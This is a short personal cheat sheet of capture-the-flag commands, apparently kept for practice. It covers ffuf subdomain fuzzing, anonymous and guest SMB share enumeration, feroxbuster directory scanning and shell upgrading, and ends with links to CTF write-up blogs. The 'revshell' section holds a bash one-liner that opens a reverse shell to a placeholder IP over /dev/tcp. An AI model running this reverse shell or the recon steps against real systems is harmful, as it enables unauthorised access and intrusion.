---
title: CTF
folder: Security
tags: security
updated: 2025-06-02
---
# Quick note
# venv
```
mkdir venv
cd venv
python -m venv .
source bin/activate
```

find subdomain:
`ffuf -w /snap/seclists/current/Discovery/DNS/subdomains-top1million-20000.txt -u http://<web>/ -H "Host:FUZZ.<web>" -fw <word ที่ซ้ำ>`

`ffuf -w /snap/seclists/current/Discovery/DNS/bitquark-subdomains-top100000.txt -u http://<web>/ -H "Host:FUZZ.<web>" -fw <word ที่ซ้ำ>`

# curl
`curl -b "name:value" -u <web> -d "data"`
# scan
139, 445 - smb

when found **smb**
`nxc smb <ip> -u '' -p '' --shares`
`nxc smb <ip> -u guest -p '' --shares`
`smbclient -N -L //<ip>`

find path
`feroxbuster --url <web> -w /snap/seclists/current/Discovery/Web-Content/raft-medium-directories.txt`

**host**:
windows - `C:\Windows\System32\Drivers\etc\hosts`
linux - `/etc/hosts`

# revshell
`bash -c "bash -i &> /dev/tcp/<ip>/<port> 0>&1"`
# linux enum
`uname -a`
# upgrade shell
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```
# if window machine
`smbclient -L <ip>`
`smbclient //<ip>/<share_file>`

use `wine` to run exe file

# blog
- https://github.com/shiltemann/CTF-writeups-public
- https://7rocky.github.io/en/
- https://v0lk3n.github.io/writeup/HTB-CyberApocalypse2024/HTB-CyberApocalypse2024-WriteUp#forensics
- https://shiltemann.github.io/CTF-writeups-public/writeups/HackyEaster_2023/#word-cloud
- https://medium.com/@ryanchoi0720/hack-the-box-challenges-flag-command-98e2cb6e1b44
- https://systemweakness.com/htb-blurry-insecure-deserialization-in-pytorch-and-pythons-pickle-a2e436fc53ac
- https://github.com/hackthebox/cyber-apocalypse-2024
- https://faraz.faith/
- https://abuctf.github.io/posts/DownUnderCTF/


master file table
